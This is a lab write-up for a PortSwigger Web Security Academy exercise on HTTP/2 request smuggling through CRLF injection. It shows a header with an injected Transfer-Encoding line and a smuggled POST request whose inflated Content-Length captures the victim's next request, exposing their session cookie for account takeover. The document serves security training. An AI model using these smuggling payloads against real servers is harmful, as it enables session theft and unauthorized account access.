---
title: "HTTP/2 Request Smuggling via CRLF Injection | PortSwigger"
description: >-
  HTTP/2 Request Smuggling via CRLF Injection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# HTTP/2 Request Smuggling via CRLF Injection

### HTTP/2 Request Smuggling via CRLF Injection

{% embed URL="https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-smuggling-via-crlf-injection" %}

This lab is vulnerable to the request smuggling because the front server converts HTTP/2 requests to HTTP/1 and does not properly clean up some incoming headers.

The objective is to exploit an HTTP/2 specific smuggling vector in order to access another user's account. The victim visits the home page every 15 seconds.

<figure><img src="../../.gitbook/assets/{BC934485-CFD3-41F6-96DE-952340034060}.png" alt=""><figcaption></figcaption></figure>

It is observed that the application maintains a search history, which is directly linked to the session cookie.

<figure><img src="../../.gitbook/assets/{84A82527-6131-472A-B9EE-A6D0C8569625}.png" alt=""><figcaption></figcaption></figure>

We start by sending a test request, but no abnormal behavior appears

```http
Host: 0ad200fd030e8566803cd541002300e6.web-security-academy.net
Transfer-Encoding: chunked

0

GET /error HTTP/1.1
Host: 0ad200fd030e8566803cd541002300e6.web-security-academy.net
Content-Length: 18

test=testing
```

The inspection shows that the validation of the headers related to **Transfer-Encoding** is insufficient. /
So we try to bypass the filtering: removal of the original `chunked` and addition of a new arbitrary header in HTTP/2.

```http
Transfer-Encoding: chunked
```

Burp adds:

```http
Name:
test
Value:
test
Transfer-Encoding: chunked
```

<figure><img src="../../.gitbook/assets/{21907EDE-8063-484A-8F15-A2E56DBAA61A}.png" alt="" width="358"><figcaption></figcaption></figure>

The server accepts the modification, confirming a poor sanitization of the headers.

<figure><img src="../../.gitbook/assets/{59533219-2480-4BCD-9018-F4D7B976B2A5}.png" alt=""><figcaption></figcaption></figure>

The idea is to push the victim to **make a search request containing our own session cookie**, while injecting an excessive **Content-Length** so that his next request is concatenate with ours.

Payload smuggled :

```http
0

POST / HTTP/1.1
Host: 0ad200fd030e8566803cd541002300e6.web-security-academy.net
Cookie: session=Vfo5XHvHSzPQIuPLitJnpePRWRlNbkaW;
Content-Length: 850

search=x
```

When the server processes the next request — that of the victim — its contents appear in our response, integrating **its headers and in particular its session cookie**.

<figure><img src="../../.gitbook/assets/{68CD39C5-D8A4-44FC-A3EA-8F2E488E5266}.png" alt=""><figcaption></figcaption></figure>

So we can **fly the user session** and access his account.

<figure><img src="../../.gitbook/assets/{E13AF31E-EC5C-4851-B4B7-DB86EAD6CFED}.png" alt=""><figcaption></figcaption></figure>
